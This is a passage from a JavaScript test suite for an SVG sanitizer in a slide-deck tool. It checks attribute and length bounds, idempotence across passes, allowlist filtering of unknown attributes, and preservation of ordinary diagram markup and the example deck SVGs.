  const names = ["x", "y", "width", "height", "opacity", "fill-opacity", "stroke-opacity", "stroke-width", "fill-rule", "stroke-linecap", "stroke-linejoin", "stroke-miterlimit", "stroke-dashoffset", "paint-order", "vector-effect", "display", "visibility", "shape-rendering", "image-rendering", "text-rendering", "color-rendering", "color-interpolation", "clip-rule", "mask-type", "cx", "cy", "r", "rx", "ry", "x1", "y1", "x2", "y2", "dx", "dy", "rotate", "method", "spacing", "side", "text-anchor", "dominant-baseline", "baseline-shift", "font-size", "font-stretch", "font-style", "font-variant", "font-weight", "letter-spacing", "word-spacing", "text-decoration", "direction", "unicode-bidi", "writing-mode", "mode", "slope", "intercept", "amplitude", "exponent", "transform", "fill", "stroke", "color", "stroke-dasharray", "points", "d", "offset"];
  const attrs = (n) => names.slice(0, n).map((k) => `${k}="1"`).join(" ");
  const passes = (raw) => { const a = sanitizeSvgMarkup(raw), b = sanitizeSvgMarkup(a), c = sanitizeSvgMarkup(b); return [a, b, c]; };
  const count = (out, tag) => { const el = out && parseXml(out).querySelector(tag); return el ? Array.from(el.attributes).filter((a) => a.namespaceURI !== NS.xmlns).length : -1; };
  const check = (label, raw, tag, want) => {
    const [a, b, c] = passes(raw);
    if (a !== b || b !== c) problems.push(`${label}: pass 1 is not accepted unchanged by pass 2 / 3`);
    if (count(a, tag) !== want) problems.push(`${label}: ${count(a, tag)} attributes on <${tag}>, want ${want}`);
  };
  // Attribute bound: 64 deck attributes are kept, 65 are not; what the
  // sanitizer adds (declarations, the two link constants) does not count.
  for (const n of [62, 63, 64, 65]) {
    check(`image, ${n} attributes`, `<svg xmlns="${NS.svg}"><image ${attrs(n)}/><rect/></svg>`, "image", n <= 64 ? n : -1);
    check(`image, ${n} attributes + aliased reference`, `<svg xmlns="${NS.svg}"><g xmlns:x="${X}"><image x:href="#f" ${attrs(n)}/></g><rect/></svg>`, "image", n + 1 <= 64 ? n + 1 : -1);
    check(`image, ${n} attributes + alias declared on it`, `<svg xmlns="${NS.svg}"><image xmlns:x="${X}" x:href="#f" ${attrs(n)}/><rect/></svg>`, "image", n + 1 <= 64 ? n + 1 : -1);
    check(`image, ${n} attributes + standard reference`, `<svg xmlns="${NS.svg}" xmlns:xlink="${X}"><image xlink:href="#f" ${attrs(n)}/><rect/></svg>`, "image", n + 1 <= 64 ? n + 1 : -1);
    check(`a, ${n} attributes + external link`, `<svg xmlns="${NS.svg}"><a href="https://example.com/" ${attrs(n)}><rect/></a><rect/></svg>`, "a", n + 1 <= 64 ? n + 3 : -1);
    check(`a, ${n} attributes + external link + deck target / rel`, `<svg xmlns="${NS.svg}"><a href="https://example.com/" target="_blank" rel="noopener noreferrer" ${attrs(n)}><rect/></a><rect/></svg>`, "a", n + 1 <= 64 ? n + 3 : -1);
    check(`root svg, ${n} attributes + aliased reference inside`, `<svg xmlns="${NS.svg}" xmlns:x="${X}" ${attrs(n)}><image x:href="#f"/></svg>`, "image", n <= 64 ? 1 : -1);
  }
  // Many declarations cannot carry an element past the cheap length test.
  if (/<image/.test(sanitizeSvgMarkup(`<svg xmlns="${NS.svg}"><image ${Array.from({ length: 40 }, (_, i) => `xmlns:p${i}="urn:u"`).join(" ")} ${attrs(40)}/><rect/></svg>`))) problems.push("an element with 80 attributes (40 declarations) must be dropped");
  // Length bound: an output is never longer than the bound, so it is always
  // accepted again. Text that grows when it is escaped is rejected in pass 1.
  const pad = (open, close, fill, len) => open + fill.repeat(Math.floor((len - open.length - close.length) / fill.length)) + "a".repeat((len - open.length - close.length) % fill.length) + close;
  const o = `<svg xmlns="${NS.svg}"><text>`, c = "</text></svg>";
  const growth = [
    ["plain text at the bound", pad(o, c, "a", 1000000), true],
    ["text with > at the bound", pad(o, c, "a>", 1000000), false],
    ["text with > just under the bound", pad(o, c, "a>", 999990), false],
    ["quotes in an attribute value", pad(`<svg xmlns="${NS.svg}"><text font-family='`, `'>t</text></svg>`, 'a"', 999990), false],
    ["external links (constants added)", pad(`<svg xmlns="${NS.svg}">`, "</svg>", '<a href="https://e.co/"><rect/></a>', 999990), false],
    ["fragment at the bound (wrapper added)", pad("<text>", "</text><rect/>", "a", 1000000), false],
  ];
  for (const [label, raw, keep] of growth) {
    const [a, b, d] = passes(raw);
    if (raw.length > 1000000) problems.push(`${label}: test input above the bound`);
    if (a !== b || b !== d) problems.push(`${label}: pass 1 (${a.length}) is not accepted unchanged by pass 2 (${b.length})`);
    if (a.length > 1000000) problems.push(`${label}: output of ${a.length} characters`);
    if (keep !== (a !== "")) problems.push(`${label}: ${keep ? "must be kept" : "must be rejected in pass 1"}`);
  }
  // (The element-bound edge — the emitted wrapper is an element of the next
  // pass — is tested in the browser suite: jsdom needs about 40 s for one
  // pass over 50,000 siblings.)
  // Namespace bound: the wrapper adds a declaration and two tag starts.
  {
    const raw = `<text>${"xmlns ".repeat(1000)}</text>${"<g/>".repeat(998)}`;
    const [a, b, d] = passes(raw);
    if (a !== b || b !== d) problems.push("namespace bound edge: pass 1 is not accepted unchanged by pass 2");
    if (!sanitizeSvgMarkup(`<text>${"xmlns ".repeat(900)}</text>${"<g/>".repeat(998)}`)) problems.push("namespace bound: markup under the edge must be kept");
  }
  // Output bound: references under an alias do not multiply the output.
  {
    const raw = `<svg xmlns="${NS.svg}"><g xmlns:x="${X}">${'<image x:href="#f"/>'.repeat(5000)}</g></svg>`;
    const [a, b, d] = passes(raw);
    if ((a.match(/xmlns:xlink=/g) || []).length !== 1 || (a.match(/xlink:href="#f"/g) || []).length !== 5000 || a.length > 1.5 * raw.length) problems.push(`5,000 aliased references: ${a.length} characters from ${raw.length}, ${(a.match(/xmlns:xlink=/g) || []).length} declarations`);
    if (a !== b || b !== d) problems.push("5,000 aliased references: not stable");
  }
  report("own output passes every bound: attribute, length, namespace edges; output bound", problems);
}

// Attribute ALLOWLIST: an attribute nobody listed is dropped; the vocabulary
// real diagrams use is kept verbatim (positive control — without it an
// always-drop sanitizer would pass).
{
  const junk = sanitizeSvgMarkup('<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 9 9" contenteditable="true" foo="1" draggable="true" hidden="" inert="" popover="" is="x" slot="s" part="p" nonce="n" accesskey="k" crossorigin="x" formaction="x" action="x" background="x" poster="x" attributeName="href" begin="0s" to="x"><rect foo="1" FOO="2" width="1" height="1"/></svg>');
  const kept = allEls(parseXml(junk)).flatMap((el) => Array.from(el.attributes).map((a) => a.name)).sort().join(",");
  report("unknown attributes are dropped (allowlist, not denylist)", kept === "height,viewBox,width,xmlns" ? [] : [kept]);

  const good = '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 100" width="100" height="100" preserveAspectRatio="xMidYMid meet"><defs><linearGradient id="g" x1="0" y1="0" x2="1" y2="1" gradientUnits="objectBoundingBox" gradientTransform="rotate(45)" spreadMethod="pad"><stop offset="0" stop-color="#f00" stop-opacity="0.5"/></linearGradient><marker id="m" markerWidth="6" markerHeight="6" refX="3" refY="3" orient="auto" markerUnits="strokeWidth" overflow="visible"><path d="M0 0L6 3L0 6z"/></marker><filter id="f" x="-10%" y="-10%" width="120%" height="120%" filterUnits="objectBoundingBox"><feGaussianBlur in="SourceGraphic" stdDeviation="2" result="b"/><feColorMatrix type="matrix" values="1 0 0 0 0 0 1 0 0 0 0 0 1 0 0 0 0 0 1 0"/><feTurbulence type="fractalNoise" baseFrequency="0.9" numOctaves="2" seed="1"/><feComponentTransfer><feFuncA type="linear" slope="0.5"/></feComponentTransfer></filter><clipPath id="c" clipPathUnits="userSpaceOnUse"><rect width="50" height="50"/></clipPath><pattern id="p" patternUnits="userSpaceOnUse" patternTransform="scale(2)" width="4" height="4"><circle cx="2" cy="2" r="1"/></pattern><mask id="k" maskUnits="userSpaceOnUse" maskContentUnits="userSpaceOnUse"><rect width="9" height="9" fill="#fff"/></mask></defs><g transform="translate(1 2)" opacity="0.9" style="fill:#123456"><rect x="1" y="1" rx="2" ry="2" width="8" height="8" fill="url(#g)" stroke="#000" stroke-width="1" stroke-dasharray="2 1" stroke-linecap="round" stroke-linejoin="round" filter="url(#f)" clip-path="url(#c)" mask="url(#k)" fill-rule="evenodd" vector-effect="non-scaling-stroke"/><line x1="0" y1="0" x2="9" y2="9" marker-end="url(#m)"/><polyline points="0,0 1,1"/><ellipse cx="5" cy="5" rx="3" ry="2" fill="url(#p)"/><text x="5" y="5" dx="1" dy="1" text-anchor="middle" dominant-baseline="middle" font-family="Inter, sans-serif" font-size="12" font-weight="600" font-style="italic" letter-spacing="1" textLength="20" lengthAdjust="spacing"><tspan fill="#f00">a</tspan></text><a href="https://example.com/" target="_blank" rel="noopener noreferrer"><circle cx="1" cy="1" r="1"/></a></g></svg>';
  const out = sanitizeSvgMarkup(good);
  const shape = (s) => allEls(parseXml(s)).map((el) => el.localName + ":" + Array.from(el.attributes).map((a) => a.name + "=" + a.value).sort().join("|")).join("\n");
  report("diagram vocabulary (geometry, paint, gradient, marker, filter, text, link) is kept verbatim", out && shape(out) === shape(good) ? xmlViewProblems(out) : ["attributes changed: " + out.slice(0, 300)]);
}

// Every SVG in the shipped example decks: sanitizing never empties a diagram,
// the output holds the XML-view invariant, and a second pass changes nothing.
{
  const svgs = [];
  const visit = (v) => {
    if (typeof v === "string") { if (/<(?:svg|g|rect|path|circle|line|text|defs)\b/.test(v)) svgs.push(v); }
    else if (Array.isArray(v)) v.forEach(visit);
    else if (v && typeof v === "object") Object.values(v).forEach(visit);
  };
  for (const dir of ["examples", "skills/vela-slides/examples"]) {
    const abs = path.join(REPO, dir);
    if (!fs.existsSync(abs)) continue;
    for (const f of fs.readdirSync(abs)) {
      if (!/\.(vela|json)$/.test(f)) continue;
      try { visit(JSON.parse(fs.readFileSync(path.join(abs, f), "utf8"))); } catch (_) { /* not a deck */ }
    }
  }
  const problems = [];
  for (const s of svgs) {
    const out = sanitizeSvgMarkup(s);
    if (!out) problems.push("example SVG emptied: " + s.slice(0, 80));
    problems.push(...xmlViewProblems(out));
    if (out && sanitizeSvgMarkup(out) !== out) problems.push("not idempotent: " + s.slice(0, 80));
  }
  if (svgs.length === 0) problems.push("no example SVG found (check would be vacuous)");
  report(`example-deck SVGs (${svgs.length}) survive and hold the XML-view invariant`, problems);
}

console.log(`\n  ${passed} passed, ${failed} failed`);
process.exit(failed === 0 ? 0 : 1);
